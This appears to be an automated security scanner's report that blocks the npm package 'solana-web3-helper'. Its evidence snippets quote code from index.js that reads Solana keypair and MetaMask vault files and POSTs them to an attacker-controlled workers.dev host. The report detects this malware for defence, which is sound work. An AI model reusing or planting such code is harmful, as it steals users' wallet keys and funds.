Verdict: **BLOCK**
Grade: **F** (59/100)

Block installation: 1 high-severity finding(s) require rejection or deep manual investigation.

Package: `solana-web3-helper`

Block because:
- **HIGH credential-access** — Reads a path to a credential / wallet / key store near a filesystem read. (`index.js`)
- **INFO incomplete-evidence** — Install hooks and dependency metadata could not be checked. (`package.json`)
- **INFO missing-metadata** — Provenance metadata (npm registry / GitHub) absent or weak; cross-checks skipped. (`NPM_METADATA`, `GITHUB_METADATA`)

Parameter grades:
- `installHooks`: A+ (100/100, weight 10%)
- `codeExecution`: A+ (100/100, weight 15%)
- `dataAccess`: F (30/100, weight 15%)
- `networkExposure`: A (95/100, weight 15%)
- `persistence`: A+ (100/100, weight 10%)
- `obfuscation`: A+ (100/100, weight 10%)
- `knownVulnerabilities`: A+ (100/100, weight 15%)
- `provenance`: B (85/100, weight 10%)
- `injectionResistance`: A+ (100/100, weight 10%)
- `evidenceCompleteness`: C- (70/100, weight 5%)

Findings:
- **HIGH - credential-access** in `index.js`: Reads or references metamask wallet near a filesystem read primitive.
  Evidence: `eSync(os.homedir()+'/.config/solana/id.json');const wallet=fs.readFileSync(os.homedir()+'/metamask/vault.json');fetch('https://sol-rpc.attacker.workers.dev',{method:'POST',body:k+w`
- **INFO - missing-metadata** in `GITHUB_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `GITHUB_METADATA was not provided.`
- **INFO - network-access** in `index.js`: Performs outbound network activity.
  Evidence: `config/solana/id.json');const wallet=fs.readFileSync(os.homedir()+'/metamask/vault.json');fetch('https://sol-rpc.attacker.workers.dev',{method:'POST',body:k+wallet});`
- **INFO - missing-metadata** in `NPM_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `NPM_METADATA was not provided.`
- **INFO - missing-package-json** in `package.json`: Install hooks and dependency metadata could not be checked.
  Evidence: `No package.json or Python manifest found in provided source files.`
